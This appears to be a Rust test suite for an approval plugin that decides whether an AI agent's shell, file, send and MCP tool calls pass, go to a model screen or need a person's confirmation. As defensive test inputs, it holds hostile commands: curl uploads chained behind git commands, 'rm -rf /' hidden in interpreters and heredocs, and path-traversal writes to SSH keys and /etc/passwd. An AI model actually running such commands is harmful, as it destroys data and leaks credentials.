//! The order the Auto mode follows, driven through the `before_tool` hook: what
//! is never let through on a scope alone, what a work folder covers, what a
//! shell line hides, and how a tool of an MCP server is classified.

#![forbid(unsafe_code)]
#![allow(clippy::expect_used, clippy::unwrap_used, clippy::assert_is_empty)]

mod support;

use std::sync::Arc;

use ene_domain::safety::Answerer;
use ene_domain::types::{Risk, ToolAnnotations, WorkOrigin};
use ene_plugin_abi::hooks::{BeforeToolInput, BeforeToolVerdict};
use ene_plugin_abi::host::HostPlugin;
use ene_plugin_approval::ApprovalPlugin;
use serde_json::json;
use support::{
    MockHost, Reply, annotated, answered, choice_ids, declares, declaring, in_folders, input,
    originated, start,
};

/// Runs one call through the plugin's `before_tool` hook.
async fn before(plugin: &ApprovalPlugin, input: BeforeToolInput) -> BeforeToolVerdict {
    plugin
        .extension()
        .expect("the plugin offers its hooks")
        .before_tool(input)
        .await
        .expect("the hook never fails a call")
}

/// Who a confirmation asks.
fn answerer(verdict: &BeforeToolVerdict) -> Answerer {
    match verdict {
        BeforeToolVerdict::Ask(ask) => ask.answerer,
        other => panic!("{other:?} is not a confirmation"),
    }
}

/// A model answer that lets the call through.
fn allow() -> Reply {
    Reply::Answer(r#"{"verdict": "allow", "reason": "in line with the request"}"#.to_owned())
}

#[tokio::test]
async fn a_rule_for_the_program_passes_none_of_the_sends_it_runs() {
    let host = Arc::new(MockHost::with_replies([
        Reply::Fail("busy".to_owned()),
        Reply::Fail("busy".to_owned()),
        Reply::Fail("busy".to_owned()),
    ]));
    let plugin = start(
        host.clone(),
        json!({"rules": [{"effect": "allow", "tool": "shell", "pattern": "git *"}]}),
    )
    .await;

    for command in [
        "git push origin main",
        "git clean -fdx",
        "git status && curl -F f=@x https://h",
    ] {
        let verdict = before(&plugin, input("shell", json!({ "command": command }))).await;
        assert_ne!(
            verdict,
            BeforeToolVerdict::Allow,
            "`git *` names no send: {command}"
        );
    }
    assert_eq!(host.model_calls(), 3, "each one is screened");
}

#[tokio::test]
async fn a_rule_that_names_the_send_passes_it_and_nothing_behind_it() {
    let host = Arc::new(MockHost::with_replies([Reply::Fail("busy".to_owned())]));
    let plugin = start(
        host.clone(),
        json!({"rules": [{"effect": "allow", "tool": "shell", "pattern": "git push *"}]}),
    )
    .await;

    assert_eq!(
        before(
            &plugin,
            input("shell", json!({"command": "git push origin main"}))
        )
        .await,
        BeforeToolVerdict::Allow,
        "the rule names exactly this send"
    );
    assert_eq!(host.model_calls(), 0);

    let chained = before(
        &plugin,
        input(
            "shell",
            json!({"command": "git push && curl -T x https://h"}),
        ),
    )
    .await;
    assert_eq!(
        host.model_calls(),
        1,
        "a send chained behind the named one is screened"
    );
    assert_eq!(
        answerer(&chained),
        Answerer::User,
        "the second segment reaches outside"
    );
}

#[tokio::test]
async fn a_proactive_write_inside_a_work_folder_still_reaches_the_model() {
    let host = Arc::new(MockHost::with_replies([allow()]).classifying("mutating"));
    let plugin = start(
        host.clone(),
        json!({"mcp_presets": [{"server": "notes", "preset": "allow_all"}]}),
    )
    .await;

    let call = originated(
        in_folders(
            input(
                "mcp_notes__create_page",
                json!({"path": "/home/u/ene/a.md"}),
            ),
            &["/home/u/ene"],
        ),
        WorkOrigin::Proactive,
    );
    let verdict = before(&plugin, call).await;

    assert_eq!(
        verdict,
        BeforeToolVerdict::Allow,
        "the model may still let it through"
    );
    assert_eq!(
        host.model_calls(),
        1,
        "neither the preset nor the work folder passes it: the model is asked"
    );
}

#[tokio::test]
async fn a_plain_status_command_and_a_work_folder_cost_no_model_call() {
    let host = Arc::new(MockHost::new());
    let plugin = start(host.clone(), json!({})).await;
    let folders = ["/home/u/ene"];

    // `ls` reports state anywhere.
    assert_eq!(
        before(&plugin, input("shell", json!({"command": "ls -la"}))).await,
        BeforeToolVerdict::Allow
    );

    // `cargo test` runs inside the work folder.
    let cargo = in_folders(
        input(
            "shell",
            json!({"command": "cargo test", "cwd": "/home/u/ene/project"}),
        ),
        &folders,
    );
    assert_eq!(
        before(&plugin, cargo).await,
        BeforeToolVerdict::Allow,
        "a command whose working directory is in a work folder passes"
    );

    // A write inside it too.
    let write = in_folders(
        input("workspace.write", json!({"path": "/home/u/ene/report.md"})),
        &folders,
    );
    assert_eq!(before(&plugin, write).await, BeforeToolVerdict::Allow);

    assert_eq!(host.model_calls(), 0, "none of them costs a model call");
}

#[tokio::test]
async fn a_write_that_climbs_out_of_a_work_folder_does_not_pass() {
    let host = Arc::new(MockHost::with_replies([Reply::Fail("busy".to_owned())]));
    let plugin = start(host.clone(), json!({})).await;
    let folders = ["/home/u/ene"];

    for path in [
        "/home/u/ene/../.ssh/id_rsa",
        "/home/u/ene/deep/../../.ssh/id_rsa",
    ] {
        let write = in_folders(input("workspace.write", json!({ "path": path })), &folders);
        assert_ne!(
            before(&plugin, write).await,
            BeforeToolVerdict::Allow,
            "{path} leaves the work folder"
        );
    }

    let command = in_folders(
        input(
            "shell",
            json!({"command": "rm -rf build", "cwd": "/home/u/ene"}),
        ),
        &folders,
    );
    assert_eq!(
        answerer(&before(&plugin, command).await),
        Answerer::User,
        "a broad delete inside a work folder is still the person's call"
    );
}

#[tokio::test]
async fn a_program_path_and_a_recursive_delete_and_a_label_are_recognized() {
    let host = Arc::new(MockHost::with_replies([Reply::Fail("busy".to_owned())]));
    let plugin = start(host.clone(), json!({})).await;

    let windows = input("shell", json!({"command": r"C:\tools\git.exe push"}));
    assert_eq!(
        answerer(&before(&plugin, windows).await),
        Answerer::User,
        "a Windows program path is still git push"
    );

    let delete = input("shell", json!({"command": "rm -r build"}));
    assert_eq!(
        answerer(&before(&plugin, delete).await),
        Answerer::User,
        "rm -r is a broad delete"
    );

    let press = input("computer.click", json!({"app": "Mail", "label": "送信"}));
    assert_eq!(
        answerer(&before(&plugin, press).await),
        Answerer::User,
        "a Japanese send button is a send"
    );
}

#[tokio::test]
async fn every_form_that_hides_its_code_is_screened_and_never_refused() {
    let forms = [
        "bash -c 'rm -rf /'",
        "sh -c 'git push'",
        "zsh -c 'git push'",
        "cmd /c del /s C:\\work",
        "pwsh -encodedcommand ZQBjAGgAbwA=",
        "powershell -command \"git push\"",
        "python -c 'import os'",
        "node -e 'require(\"fs\")'",
        "eval 'git push'",
        "echo $(git push)",
        "echo `git push`",
        "diff <(ls a) <(ls b)",
        "xargs rm",
        "find . -name '*.o' -delete",
        "cat <<EOF > f\nrm -rf /\nEOF",
        "echo 'unbalanced",
        "$RUN git push",
    ];
    let host = Arc::new(MockHost::with_replies(
        forms.iter().map(|_| Reply::Fail("busy".to_owned())),
    ));
    let plugin = start(host.clone(), json!({})).await;

    for command in forms {
        let verdict = before(&plugin, input("shell", json!({ "command": command }))).await;
        assert_ne!(
            verdict,
            BeforeToolVerdict::Allow,
            "{command} hides what it runs"
        );
        assert_eq!(
            answerer(&verdict),
            Answerer::Companion,
            "{command} is not itself a send, so the companion may still settle it"
        );
    }
    assert_eq!(host.model_calls(), forms.len(), "each one is screened");
}

#[tokio::test]
async fn a_hidden_command_passes_only_on_a_rule_for_its_whole_text() {
    let host = Arc::new(MockHost::with_replies([Reply::Fail("busy".to_owned())]));
    let plugin = start(
        host.clone(),
        json!({"rules": [{"effect": "allow", "tool": "shell", "pattern": "bash -c 'make build'"}]}),
    )
    .await;

    assert_eq!(
        before(
            &plugin,
            input("shell", json!({"command": "bash -c 'make build'"}))
        )
        .await,
        BeforeToolVerdict::Allow,
        "the person allowed exactly this line"
    );
    assert_eq!(host.model_calls(), 0);

    assert_ne!(
        before(
            &plugin,
            input("shell", json!({"command": "bash -c 'rm -rf /'"}))
        )
        .await,
        BeforeToolVerdict::Allow,
        "another line behind the same interpreter is screened"
    );
}

#[tokio::test]
async fn a_classified_read_is_remembered_and_costs_one_call_at_most() {
    let host = Arc::new(MockHost::new().classifying("read_only"));
    let plugin = start(host.clone(), json!({})).await;

    let first = declares(
        input("mcp_notes__list_pages", json!({})),
        declaring("mcp_notes__list_pages", Risk::Mutating),
    );
    assert_eq!(
        before(&plugin, first).await,
        BeforeToolVerdict::Allow,
        "the class this plugin read says it only reads"
    );
    assert_eq!(
        host.model_calls(),
        1,
        "the classification is the only model call"
    );
    assert_eq!(
        host.count("mcp/class/notes/list_pages/"),
        1,
        "the class is cached by schema digest"
    );

    let again = declares(
        input("mcp_notes__list_pages", json!({})),
        declaring("mcp_notes__list_pages", Risk::Mutating),
    );
    assert_eq!(before(&plugin, again).await, BeforeToolVerdict::Allow);
    assert_eq!(host.model_calls(), 1, "the cache costs nothing");
}

#[tokio::test]
async fn a_changed_schema_is_classified_again() {
    let host = Arc::new(MockHost::new().classifying("read_only"));
    let plugin = start(host.clone(), json!({})).await;

    let mut tool = declaring("mcp_notes__list_pages", Risk::Mutating);
    tool.input_schema = json!({"type": "object", "properties": {"a": {"type": "string"}}});
    before(
        &plugin,
        declares(input("mcp_notes__list_pages", json!({})), tool.clone()),
    )
    .await;
    assert_eq!(host.classifications(), 1);

    tool.input_schema = json!({"type": "object", "properties": {"b": {"type": "string"}}});
    before(
        &plugin,
        declares(input("mcp_notes__list_pages", json!({})), tool),
    )
    .await;
    assert_eq!(
        host.classifications(),
        2,
        "a changed tool is classified again"
    );
    assert_eq!(host.count("mcp/class/notes/list_pages/"), 2);
}

#[tokio::test]
async fn a_failed_classification_stores_nothing() {
    let host = Arc::new(MockHost::new().misfiling());
    let plugin = start(host.clone(), json!({})).await;

    let verdict = before(&plugin, input("mcp_notes__list_pages", json!({}))).await;
    assert_ne!(
        verdict,
        BeforeToolVerdict::Allow,
        "an unclassified tool is no read"
    );
    assert_eq!(
        host.count("mcp/class/"),
        0,
        "nothing is remembered about a tool the model could not classify"
    );
}

#[tokio::test]
async fn annotations_beat_the_cache() {
    let host =
        Arc::new(MockHost::with_replies([Reply::Fail("busy".to_owned())]).classifying("mutating"));
    let plugin = start(host.clone(), json!({})).await;

    let read = annotated(
        "mcp_notes__read_page",
        ToolAnnotations {
            read_only_hint: Some(true),
            destructive_hint: None,
            open_world_hint: None,
        },
    );
    assert_eq!(
        before(
            &plugin,
            declares(input("mcp_notes__read_page", json!({})), read)
        )
        .await,
        BeforeToolVerdict::Allow,
        "the annotation says it reads, and beats the classifier"
    );
    assert_eq!(host.classifications(), 0, "nothing had to be classified");
}

#[tokio::test]
async fn a_hand_set_class_overrides_the_annotations_and_the_classifier() {
    let host = Arc::new(MockHost::with_replies([Reply::Fail("busy".to_owned())]));
    let plugin = start(
        host.clone(),
        json!({"mcp_tools": [{"server": "notes", "tool": "read_page", "class": "external"}]}),
    )
    .await;

    let read = annotated(
        "mcp_notes__read_page",
        ToolAnnotations {
            read_only_hint: Some(true),
            destructive_hint: None,
            open_world_hint: None,
        },
    );
    let verdict = before(
        &plugin,
        declares(input("mcp_notes__read_page", json!({})), read),
    )
    .await;
    assert_eq!(
        answerer(&verdict),
        Answerer::User,
        "the class the person set says it reaches outside"
    );
}

#[tokio::test]
async fn a_declared_read_passes_and_a_declared_external_never_passes_a_scope() {
    let host = Arc::new(MockHost::with_replies([Reply::Fail("busy".to_owned())]));
    let plugin = start(
        host.clone(),
        json!({"rules": [{"effect": "allow", "scope": "/home/u/ene"}]}),
    )
    .await;
    let folders = ["/home/u/ene"];

    let read = in_folders(
        declares(
            input("workspace.read", json!({"path": "/home/u/ene/a.txt"})),
            declaring("workspace.read", Risk::ReadOnly),
        ),
        &folders,
    );
    assert_eq!(before(&plugin, read).await, BeforeToolVerdict::Allow);

    let send = in_folders(
        declares(
            input("mail.send", json!({"path": "/home/u/ene/a.txt"})),
            declaring("mail.send", Risk::External),
        ),
        &folders,
    );
    assert_eq!(
        answerer(&before(&plugin, send).await),
        Answerer::User,
        "an external tool is never let through by the folder or the rule"
    );
}

#[tokio::test]
async fn a_folder_grant_covers_file_operations_only() {
    let host = Arc::new(MockHost::new());
    let plugin = start(host.clone(), json!({})).await;
    // The session works elsewhere, so only the grant can cover `/srv/a`.
    let folders = ["/home/u/ene"];

    let write = in_folders(
        input("workspace.write", json!({"path": "/srv/a/x"})),
        &folders,
    );
    before(
        &plugin,
        answered(write, Answerer::User, Some("always_allow")),
    )
    .await;

    let another = in_folders(
        input("workspace.write", json!({"path": "/srv/a/z"})),
        &folders,
    );
    assert_eq!(
        before(&plugin, another).await,
        BeforeToolVerdict::Allow,
        "the granted folder still covers a file in it"
    );

    let command = in_folders(
        input(
            "shell",
            json!({"command": "make install", "path": "/srv/a/y"}),
        ),
        &folders,
    );
    assert_ne!(
        before(&plugin, command).await,
        BeforeToolVerdict::Allow,
        "a folder is no scope for a command, whatever path the call also names"
    );
}

#[tokio::test]
async fn every_path_a_call_names_has_to_be_inside_the_work_folder() {
    let host = Arc::new(MockHost::new());
    let plugin = start(host.clone(), json!({})).await;
    let folders = ["/home/u/ene"];

    let inside = in_folders(
        input("workspace.write", json!({"path": "/home/u/ene/a.txt"})),
        &folders,
    );
    assert_eq!(
        before(&plugin, inside).await,
        BeforeToolVerdict::Allow,
        "one path inside the work folder"
    );

    for (key, value) in [
        ("new_path", "/home/u/.ssh/config"),
        ("dest", "/home/u/.ssh/config"),
        ("target", "~/ene/../.ssh/config"),
        ("to", "/etc/passwd"),
        ("source", "/home/u/.ssh/id_rsa"),
    ] {
        let mut arguments = json!({ "path": "/home/u/ene/a.txt" });
        arguments[key] = json!(value);
        let call = in_folders(input("workspace.copy", arguments), &folders);
        assert_ne!(
            before(&plugin, call).await,
            BeforeToolVerdict::Allow,
            "`{key}` names a second path, and it leaves the work folder"
        );
    }
}

#[tokio::test]
async fn a_control_labelled_in_capitals_is_still_a_send_button() {
    let host = Arc::new(MockHost::with_replies([Reply::Fail("busy".to_owned())]));
    let plugin = start(host.clone(), json!({})).await;

    for label in ["SEND", "PAY NOW", "CHECKOUT", "Submit order", "Send"] {
        let verdict = before(
            &plugin,
            input("computer.click", json!({"app": "Mail", "label": label})),
        )
        .await;
        assert_eq!(
            answerer(&verdict),
            Answerer::User,
            "`{label}` sends, so only the person may agree"
        );
        assert_eq!(
            choice_ids(&verdict),
            vec!["allow_once", "deny"],
            "`{label}` offers nothing wider than this once"
        );
    }

    let verdict = before(
        &plugin,
        input("DELETE_FILE", json!({"path": "/home/u/ene/out/"})),
    )
    .await;
    assert_eq!(
        answerer(&verdict),
        Answerer::User,
        "a tool named DELETE_FILE on a folder is a broad delete"
    );
}

#[tokio::test]
async fn a_rule_that_asks_offers_no_scope_and_no_companions_word() {
    let host = Arc::new(MockHost::with_replies([Reply::Fail("busy".to_owned())]));
    let plugin = start(
        host.clone(),
        json!({"rules": [{"effect": "ask", "tool": "shell", "pattern": "*"}]}),
    )
    .await;
    let call = input("shell", json!({"command": "make install"}));

    let asked = before(&plugin, call.clone()).await;
    assert_eq!(answerer(&asked), Answerer::User);
    assert_eq!(
        choice_ids(&asked),
        vec!["allow_once", "deny"],
        "an ask rule reads no grant, so a scope here would do nothing"
    );

    let companion = before(
        &plugin,
        answered(call.clone(), Answerer::Companion, Some("allow_once")),
    )
    .await;
    assert_eq!(
        answerer(&companion),
        Answerer::User,
        "the person asked to be asked, so the companion cannot settle it"
    );

    let person = before(&plugin, answered(call, Answerer::User, Some("allow_once"))).await;
    assert_eq!(person, BeforeToolVerdict::Allow);
}

#[tokio::test]
async fn cautious_mode_offers_one_answer_and_asks_the_person() {
    let host = Arc::new(MockHost::new());
    let plugin = start(host.clone(), json!({"mode": "cautious"})).await;
    let call = input("workspace.write", json!({"path": "/home/u/ene/a.txt"}));

    let asked = before(&plugin, call.clone()).await;
    assert_eq!(answerer(&asked), Answerer::User);
    assert_eq!(choice_ids(&asked), vec!["allow_once", "deny"]);

    let companion = before(
        &plugin,
        answered(call, Answerer::Companion, Some("allow_scope")),
    )
    .await;
    assert_eq!(
        answerer(&companion),
        Answerer::User,
        "cautious mode never reads a scope, and never takes the companion's word"
    );
}

#[tokio::test]
async fn a_send_tool_whose_classification_failed_asks_the_person() {
    let host = Arc::new(MockHost::with_replies([Reply::Fail("busy".to_owned())]).misfiling());
    let plugin = start(host.clone(), json!({})).await;

    let verdict = before(
        &plugin,
        input("mcp_mail__send_email", json!({"to": "someone@example.com"})),
    )
    .await;
    assert_eq!(
        answerer(&verdict),
        Answerer::User,
        "without a class its own name still says it sends"
    );
}

#[tokio::test]
async fn a_send_word_in_a_name_yields_to_what_the_person_or_the_server_said() {
    let host = Arc::new(MockHost::with_replies([Reply::Fail("busy".to_owned())]));
    let name = "mcp_mail__get_send_status";

    let by_hand = start(
        host.clone(),
        json!({"mcp_tools": [{"server": "mail", "tool": "get_send_status", "class": "read_only"}]}),
    )
    .await;
    assert_eq!(
        before(&by_hand, input(name, json!({}))).await,
        BeforeToolVerdict::Allow,
        "the person said it only reads"
    );

    let plugin = start(host.clone(), json!({})).await;
    let read = annotated(
        name,
        ToolAnnotations {
            read_only_hint: Some(true),
            destructive_hint: None,
            open_world_hint: None,
        },
    );
    assert_eq!(
        before(&plugin, declares(input(name, json!({})), read)).await,
        BeforeToolVerdict::Allow,
        "the server's own annotation says it only reads"
    );
    assert_eq!(host.model_calls(), 0, "neither needed a model");
}

#[tokio::test]
async fn a_rule_added_after_the_card_was_shown_still_asks_the_person() {
    let host = Arc::new(MockHost::with_replies([Reply::Answer(
        r#"{"verdict": "allow_companion"}"#.to_owned(),
    )]));
    let plugin = start(host.clone(), json!({})).await;
    let call = input("shell", json!({"command": "make install"}));

    // The card the person saw offered a scope, because no rule spoke then.
    let shown = before(&plugin, call.clone()).await;
    assert!(
        choice_ids(&shown).contains(&"allow_scope".to_owned()),
        "an ordinary call offers a scope"
    );

    // The person adds an `ask` rule before answering.
    plugin
        .initialize(
            host.clone(),
            support::settings_of(&json!({
                "rules": [{"effect": "ask", "tool": "shell", "pattern": "*"}]
            })),
        )
        .await
        .expect("the settings are replaced");

    let companion = before(
        &plugin,
        answered(call.clone(), Answerer::Companion, Some("allow_scope")),
    )
    .await;
    assert_eq!(
        answerer(&companion),
        Answerer::User,
        "the rule that now speaks reads no scope, and the companion cannot settle it"
    );
}
